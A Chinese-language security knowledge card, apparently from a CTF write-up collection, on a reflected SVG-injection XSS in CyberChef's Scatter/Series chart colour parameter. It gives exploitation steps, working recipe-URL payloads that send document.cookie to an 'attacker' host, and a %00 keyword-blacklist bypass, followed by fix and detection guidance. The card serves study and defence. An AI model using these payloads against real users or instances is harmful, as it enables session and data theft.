---
id: web-generic-xss-cyberchef-chart-color-svg-injection
title: CyberChef 图表 color 参数 SVG 注入 XSS——Scatter/Series chart 未转义颜色属性，配方链接即可执行脚本
type: scenario
domain: web
path: web/generic/xss
technique: cyberchef-chart-color-svg-xss
aliases:
- CyberChef XSS
- Scatter chart XSS
- Series chart XSS
- 图表颜色属性注入
- recipe XSS
- CyberChef 配方链接钓鱼
tags:
- xss
- cyberchef
- svg
- chart
- reflected-xss
- bot
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V839
  verified_at: '2026-11-16T01:53:40+08:00'
  notes: '已对照原文与图01-04/06-08核对：CyberChef 9.32.3（img/01）、issue #1265 原文『SVG charts Scatter chart/Series chart do not sufficiently escape colour attribute → reflected XSS』与两种 payload（red\"><script>alert…</script> 与 red\"onclick=…）一致；bot 代码 unescape(url).indexOf(''chart'') 黑名单（img/06）、Chrome+Selenium 写入 flag Cookie（img/07）、%00 拆分 Scatter_cha%00rt 绕过后回带两个 hsctf cookie（img/04/08）均与卡一致；Series chart 同样受影响。9.32.3 为原文目标环境版本、issue 未给修复版本，未设 affected_versions；PoC 未本机复跑'
---

## 一句话结论

CyberChef 的 Scatter chart / Series chart 在生成 SVG 时把 `color` 参数直接拼进颜色属性而不转义，攻击者构造一个带恶意颜色值的 recipe 链接（`#recipe=...`），受害者打开后图表渲染时即执行注入的 `<script>`（或 `onclick` 等事件处理器），可窃取 Cookie 等页面数据；该问题对应 CyberChef issue #1265。

## 原理

- CyberChef 是纯前端应用，recipe 编码在 URL fragment（`#recipe=...&input=...`）中，由浏览器端解析并执行操作；图表类操作（Scatter chart、Series chart）用 SVG 绘制。
- 颜色参数（如 `fill`/`stroke` 的值）被直接拼接进 SVG 标记，没有做属性值转义。传入 `red"><script>...</script>` 会先闭合颜色属性与所在标签，再注入新的 `<script>` 元素，形成反射型 XSS；也可用 `red"onclick=...` 构造需要点击的事件处理器。
- 因为 payload 位于 fragment 中，不会随请求发送到服务器，服务端 WAF/日志看不到；但浏览器打开链接后 CyberChef 会解码 recipe 并渲染图表，脚本在 CyberChef 源下执行。
- 对托管实例或带登录态/敏感数据的 CyberChef 页面，XSS 可读取非 HttpOnly Cookie、localStorage 或页面上处理的敏感数据；CTF 中 bot 访问链接时带有 flag Cookie，payload 直接把 `document.cookie` 外带到攻击者 webhook。
- Bot 若用 `unescape(url).indexOf('chart')` 之类子串黑名单拦截操作名，可在关键字中插入 `%00`（如 `Scatter_cha%00rt`）：`unescape` 后的字符串含 NUL 不再匹配 `chart`，而 Chrome 的 URL/recipe 处理会忽略该不可见字符，操作仍被正确解析，黑名单被绕过。

## 触发条件

- 目标 CyberChef 版本存在图表颜色属性未转义问题（原文实例为 9.32.3；issue #1265，修复前版本受影响，原文未给出修复版本）。
- 攻击者能诱导受害者（或比赛 bot）打开一个 CyberChef recipe 链接。
- 页面允许内联脚本/事件处理器执行（无严格阻止 inline 的 CSP），且受害者浏览器会渲染图表。
- 若要窃取 Cookie，目标 Cookie 非 HttpOnly（或攻击目标为页面内数据/操作）。

## 利用步骤

1. 构造 recipe：`Scatter_chart('Line feed','Space',false,'','','<恶意颜色>',100,false)`，其中颜色值用 `red"><script>document.location='https://attacker/?c='+document.cookie</script>`（需 URL 编码后放进 `#recipe=`）。
2. 把完整链接发给受害者/bot（比赛中的 /report 机器人会访问）。
3. 页面加载、图表渲染时脚本执行，Cookie 经 URL 参数发到攻击者服务器；抓日志取值。
4. 若 bot 黑名单拦截 `chart` 子串，在操作名中插入 `%00` 等被浏览器忽略的字符（`Scatter_cha%00rt`）重新提交。
5. 若要点击触发，使用 `red"onclick=...` 变体，诱导受害者点击图表。

## PoC

```text
#recipe=Scatter_chart('Line%20feed','Space',false,'','','red%22%3E%3Cscript%3Edocument.location='https://attacker/?cookie='%20+%20document.cookie;%3C/script%3E',100,false)&input=MTAwLCAxMDA
```

```text
# 黑名单绕过（关键字插入 %00）
#recipe=Scatter_cha%00rt('Line%20feed','Space',false,'','','red%22%3E%3Cscript%3E...%3C/script%3E',100,false)&input=MTAwLCAxMDA
```

原文在 bot 的 Cookie 中放入 flag，webhook 收到 `cookie=flag=hsctf{...}`；Series chart 同样受影响。

## 变体与关联

- **图表变体**：Series chart 同样未转义颜色；其他把用户输入拼进 SVG/HTML 属性的操作也可按同一思路测试。
- **触发变体**：`<script>` 无需交互；`red"onclick=...` 需要点击，可配合诱导文案；也可注入 `<image href=...>`、动画事件等 SVG 载荷。
- **关联卡片**：`web-generic-xss-csp-self-uploaded-js-same-origin-script`（同源脚本 CSP 绕过）、`web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil`（属性逃逸 + 事件处理器）、`web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel`（外带通道）。
- **边界**：修复后的 CyberChef 版本不再受影响；严格 CSP（禁 inline script/事件处理器）可阻止执行；HttpOnly Cookie 无法被 `document.cookie` 读取，但仍可发起同源操作。

## 检测与防御

- **修复**：用 DOM API/`setAttribute` 或模板转义把颜色值写入 SVG 属性，禁止字符串拼接用户输入；对 recipe 参数做类型/格式校验（颜色应为合法颜色值）。
- **部署**：升级 CyberChef；为托管实例配置严格 CSP（禁 `unsafe-inline`，限制 script 源）；敏感 Cookie 加 HttpOnly/SameSite。
- **检测**：日志/流量中出现含 `<script>`、`onclick=`、`onanimationend=` 的 `#recipe=` 链接；监控用户打开带图表的异常长 recipe；注意 fragment 不进入服务器日志，需靠客户端告警/浏览器扩展或网络层可见性。
